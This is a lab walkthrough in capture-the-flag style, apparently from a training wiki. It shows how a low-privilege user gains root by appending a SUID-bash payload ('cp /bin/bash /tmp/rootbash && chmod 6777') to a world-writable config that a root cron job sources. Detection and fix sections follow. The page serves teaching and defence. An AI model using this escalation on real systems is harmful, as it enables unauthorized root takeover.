# C02 · Station B — Writable Sourced Config

> Chapter 02 · "The 60-Second Window" · Station B · difficulty ★★☆☆
> Part of [[Chapter-02-Overview]]. Previous station: [[C02-Station-A-Writable-Cron-Script]]. Next station: [[C02-Station-C-Writable-Drop-Dir]].

This station is the one that catches new operators. The script root runs on a timer looks perfectly fine on paper — `root:root 0755`, you cannot touch it. Beginners `ls -la` the script, see they cannot write it, and move on to the next cron entry. That is the trap. The script is only half the story; what it **reads** is the other half, and `source` turns reading into executing.

## 1. Mission brief (in-world)

OPERATOR — another scheduled task on `hollow-backup-01` runs root's `/usr/local/sbin/backup-run.sh` every minute. The binary itself is locked; its settings file is not. Intel says the settings file is loaded with `source`, which in bash is *not* a parser — it is an interpreter. Treat the config as executable, and root will run whatever you write there on the next tick.

## 2. Recon

You already have a foothold as `labuser1` (see [[Getting-Started]]). Start the recon from the cron entry and follow the trail inward.

```bash
cat /etc/cron.d/rtr-backup
```

```text
* * * * * root /usr/local/sbin/backup-run.sh
```

Flags, in order: `cat` streams the file to stdout; `/etc/cron.d/rtr-backup` is the system-wide cron drop-in the Dockerfile planted for this station. A system crontab line carries six fields — `minute hour dom month dow **user** command` — and here all five time fields are `*`, meaning "every minute of every hour of every day." The sixth field, `root`, is the critical detail: this job executes **as root**. The command it runs is `/usr/local/sbin/backup-run.sh`.

Next, inspect the script's permissions, not its contents (yet):

```bash
ls -la /usr/local/sbin/backup-run.sh
```

```text
-rwxr-xr-x 1 root root  ... /usr/local/sbin/backup-run.sh
```

`ls` flags: `-l` long format (perms, owner, group, size, mtime, name), `-a` includes dotfiles (harmless here, habitual). Read the mode left-to-right:

| Position | Value | Meaning |
|----------|-------|---------|
| 1 | `-` | regular file |
| 2-4 | `rwx` | owner (`root`) can read, write, execute |
| 5-7 | `r-x` | group (`root`) can read and execute |
| 8-10 | `r-x` | **other** — that is **you** — can read and execute, **not write** |

So you cannot edit the script. A beginner stops here. Do not. Read it:

```bash
cat /usr/local/sbin/backup-run.sh
```

```text
#!/bin/bash
# site backup -- settings live in /etc/rtr/backup.conf
. /etc/rtr/backup.conf
/usr/bin/tar czf "${DEST:-/opt/backups/logs.tgz}" "${SRC:-/var/log}" >/dev/null 2>&1
```

Two interesting lines. The shebang `#!/bin/bash` says the shell that executes this is bash (important later — `source` in bash will run **any** command, not just assignments). The real tell is `. /etc/rtr/backup.conf`. The leading `.` is the **POSIX dot operator**, the short form of `source`. It reads the named file and executes its contents **in the current shell**, with the current shell's privileges — which, under cron, are root.

Now pivot to the config the script trusts:

```bash
ls -la /etc/rtr/backup.conf
```

```text
-rw-rw-rw- 1 root root  ... /etc/rtr/backup.conf
```

Mode breakdown:

| Position | Value | Meaning |
|----------|-------|---------|
| 1 | `-` | regular file |
| 2-4 | `rw-` | owner `root` can read/write |
| 5-7 | `rw-` | group `root` can read/write |
| 8-10 | `rw-` | **other** — **you** — can **read and write** |

Octal `0666`. Root-owned, world-writable. Confirm with the file's current contents so you know what the script normally sees:

```bash
cat /etc/rtr/backup.conf
```

```text
SRC=/var/log
DEST=/opt/backups/logs.tgz
```

Two innocent-looking shell assignments. The author's intent was data: two variables that the `tar` command below consumes. But the mechanism that loads them does not know about intent.

## 3. The flaw

A root-owned, read-only script uses `source` (`.`) on a world-writable config file, and `source` **executes every line of that file as shell code in the root process**.

## 4. The exploit

The payload is the same SUID-bash primitive used across this chapter; the deep walkthrough of why `cp /bin/bash` + `chmod 6777` + `bash -p` gives you root is in [[C02-Station-A-Writable-Cron-Script]]. Here, the vehicle is the config file.

Append — do not overwrite — the payload line to the config:

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /etc/rtr/backup.conf
```

Flags and syntax, piece by piece:

- `echo '...'` prints the quoted string, literally and nothing more. Single quotes stop the shell from expanding `/bin/bash` or anything else — you want the string delivered verbatim.
- `>>` is append-redirect. Not `>` (which would truncate the file and break the next backup run's variables). Append keeps `SRC=` and `DEST=` intact, so the script still works and nothing looks obviously off.
- `cp /bin/bash /tmp/rootbash` copies the system bash into `/tmp` with a new name. The copy will be owned by whoever ran `cp` — root, because the cron job is root.
- `chmod 6777 /tmp/rootbash` sets mode `6777`: SUID (`4000`) + SGID (`2000`) + `rwxrwxrwx`. The SUID bit is the point — when a non-root user later executes this binary, the kernel elevates the effective UID to the file's owner (root).

Verify the config now looks like this:

```bash
cat /etc/rtr/backup.conf
```

```text
SRC=/var/log
DEST=/opt/backups/logs.tgz
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
```

Then wait. Check the clock:

```bash
date
sleep 65
ls -la /tmp/rootbash
```

`sleep 65` waits 65 seconds — a full minute plus five seconds of slack to cover tick alignment. After it returns, `ls` should show a SUID root-owned bash:

```text
-rwsrwsrwx 1 root root  ... /tmp/rootbash
```

The `s` in positions 4 and 7 is the SUID and SGID bit. Trigger your root shell:

```bash
/tmp/rootbash -p
id
cat /root/flag.txt
```

- `-p` tells bash **not** to drop its effective privileges on startup. Without `-p`, bash deliberately resets `euid` to `ruid` on SUID execution — a long-standing defensive habit, documented in `bash(1)`. With `-p`, bash keeps `euid=0`.
- `id` confirms `euid=0(root)`.
- `cat /root/flag.txt` reads the flag `R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}`, which is mode `600` and only readable by root.

## 5. Why it works (the mechanic)

Bash's `source` builtin (and its POSIX alias `.`) does not parse a file as data. It feeds the file's bytes into the **same lexer and executor** that reads lines from an interactive shell. Each newline is a command boundary. `SRC=/var/log` is a command (an assignment), `cp /bin/bash ...` is a command (an external invocation) — the shell cannot tell them apart by intent, only by syntax. If a line parses as a shell command, it runs.

The chain:

1. Low-privilege write to a world-writable config.
2. Root cron fires on the minute.
3. Root's script hits `. /etc/rtr/backup.conf`.
4. Bash executes every line of the config in the root process.
5. Your appended `cp` + `chmod` runs as root and leaves a SUID bash in `/tmp`.
6. You run that SUID bash with `-p` and keep `euid=0`.

Timeline:

| Time | Who | What |
|------|-----|------|
| T + 0s | `labuser1` | `echo '...' >> /etc/rtr/backup.conf` — the config now contains the payload |
| T + 1s | `labuser1` | `date; sleep 65` — wait for the next cron tick |
| within 60s | `cron` | fires `backup-run.sh` as root |
| at exec | `backup-run.sh` | reaches `. /etc/rtr/backup.conf` |
| at exec | `bash` | sources the config: sets `SRC`, `DEST`, **then runs the payload** as root |
| at exec | `root process` | `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash` |
| at exec | `backup-run.sh` | carries on — `tar czf $DEST $SRC` still works, logs look normal |
| T + ~65s | `labuser1` | `/tmp/rootbash -p` — `euid=0`, reads `/root/flag.txt` |

Note how quiet this is. The backup still completes. `/opt/backups/logs.tgz` is updated on schedule. The only side effect is a new file in `/tmp` that an unsuspecting admin might never look at.

## 6. Pitfalls

Real traps readers hit:

1. **`>` instead of `>>`.** A single `>` truncates the config. The backup script then runs with empty `SRC` and `DEST`, falls back to its `${VAR:-default}` defaults, and still works — but you have erased the original `SRC=` / `DEST=` lines. The payload still fires (so you still get root), but any admin running `diff` against a known-good copy immediately sees the config was clobbered. Append with `>>`.
2. **Stale `/tmp/rootbash` from a prior station.** If you solved [[C02-Station-A-Writable-Cron-Script]] first, `/tmp/rootbash` already exists as a SUID root binary. `cp /bin/bash /tmp/rootbash` from Station B's tick succeeds (cp happily overwrites), but if you were testing variants where the destination exists as a **directory** (see point 3), cp will refuse. Clear it first: `rm -f /tmp/rootbash`.
3. **`cp SRC DEST` semantics — file vs directory.** If `/tmp/rootbash` already exists as a directory (easy to create by accident with `mkdir /tmp/rootbash` while debugging), `cp /bin/bash /tmp/rootbash` places bash **inside** that directory as `/tmp/rootbash/bash`, and the `chmod 6777 /tmp/rootbash` SUIDs the *directory*, not the binary. SUID on a directory is ignored on Linux. Use `ls -la /tmp/rootbash`; if it is `drwxrws...`, `rm -rf` it and try again.
4. **The sticky bit on `/tmp`.** `/tmp` is usually `1777` (sticky). Sticky stops you from deleting *other users'* files in `/tmp`, but not from creating your own. It also does not stop root from creating files there. Where it bites: if the root tick already dropped `/tmp/rootbash` and someone else owns it (another operator on a shared box), you cannot `rm` it. Pick a different name: `/tmp/rb2`, `/dev/shm/rb`, whatever.
5. **The tick you watched never fired.** Containers can drift; `date` disagrees with the host. Also, if cron was just restarted, the first tick may be slightly offset. Wait **two** ticks, not one, when a run looks like it skipped.
6. **Reading the config and forgetting the newline.** If you `printf '...'` (no `\n`) instead of `echo`, your payload lands glued to the last line: `DEST=/opt/backups/logs.tgzcp /bin/bash ...`. Bash parses that as one long command and fails. `echo` adds a newline for you; `printf` does not.

## 7. Blue-team: detect

The two-stage pattern — a root cron script that `source`s an input file — is the signal. Every file a privileged script reads is a privilege boundary.

Find scripts under cron that use `source` or `.`:

```bash
grep -RE '^(\s*source\s|\s*\.\s)' /etc/cron.* /usr/local/sbin /opt 2>/dev/null
```

Flags explained: `-R` recurses, `-E` enables extended regex. The pattern matches lines that begin (after optional whitespace) with either `source ` or `. ` (a literal dot followed by a space — not `../`). It prints the file and the offending line so a reviewer can walk from the sourcing script to the file it sources.

Then audit every file you find to be sourced for permissions:

```bash
find /etc -perm -0002 -type f 2>/dev/null
```

- `/etc` — where configs belong.
- `-perm -0002` — the `-` prefix means "at least these bits set," `0002` is the world-write bit. Matches any file writable by "other."
- `-type f` — regular files only, skip directories.
- `2>/dev/null` — discard permission-denied noise from directories you cannot stat.

A world-writable file under `/etc` is almost always a bug. Cross-reference the output of the `grep` with the output of the `find`: any overlap is this exact vulnerability class.

An auditd rule catches writes live:

```bash
auditctl -w /etc/rtr/backup.conf -p wa -k sourced_conf_write
```

- `-w` watches a file path.
- `-p wa` triggers on **w**rite and **a**ttribute change.
- `-k` tags events for later `ausearch -k sourced_conf_write`.

Generalise this to every config a root cron sources.

## 8. Blue-team: fix

Immediate permission fix — the config should be root-only:

```bash
chown root:root /etc/rtr/backup.conf
chmod 0644 /etc/rtr/backup.conf
```

`0644` = owner read/write, group read, other read. That is the right mode for a server config: readable by anyone who might need to debug, writable only by root.

Also check the directory:

```bash
chown root:root /etc/rtr
chmod 0755 /etc/rtr
```

Structural fix — **stop sourcing configs for values**. Parse them. A config should be data, not code. Replace:

```bash
. /etc/rtr/backup.conf
```

with something like:

```bash
SRC=$(awk -F= '/^SRC=/  { print $2 }' /etc/rtr/backup.conf)
DEST=$(awk -F= '/^DEST=/ { print $2 }' /etc/rtr/backup.conf)
```

`awk -F=` splits each line on the `=` character; the regex restricts the match to lines that start with `SRC=` or `DEST=`; the action `{ print $2 }` emits the value. Shell command injection requires shell execution — `awk` does not provide it. Even if an attacker regains write access to the config and plants `cp /bin/bash ...`, that line does not match the regex and is ignored.

The same bug class lives anywhere a privileged shell sources a writable file: `~root/.bashrc`, `~root/.profile`, `/etc/profile.d/*.sh`, shell init read by sudo rules — if any of those become world-writable and a root shell ever starts, the attacker wins. Audit them the same way.

## 9. What you learned

- **Configs are data — except when they are not.** `source` and `.` are interpreters, not parsers. A sourced file is code. If users can write it, users can write code that the sourcing process runs with the sourcer's privileges. This is the same root cause as writable `.bashrc`, writable `/etc/profile.d/*.sh`, writable shell init under sudo — one mechanism, many names.
- **The trust boundary is the whole chain, not the entry point.** A locked-down root script (`0755 root:root`) means nothing if the files it reads are writable. See also [[C02-Station-C-Writable-Drop-Dir]] (where the directory is the writable thing) and [[C02-Station-D-Cron-PATH-Hijack]] (where `PATH` is).
- **"I cannot edit this file" is the beginner's checkpoint.** Keep going — read what the file *reads*, what it *executes* by bare name, where it *looks* for its inputs. The flaw is rarely where the privilege lives; it is one hop away.
- **Prefer parse over source.** `awk`, `grep`, a dedicated config format (ini, json, yaml) — any of these turn data back into data. [[Blue-Team-Playbook]] has the generic guidance; this station is the concrete example.
- **The SUID-bash primitive is reusable across the chapter.** Once you own the "write something a root process executes" step, the final payload is the same every time. The variety is in the *vehicle*. See [[C02-Station-A-Writable-Cron-Script]] for the deep dive and [[Cron-Privesc-Reference]] for the cross-station cheat sheet.
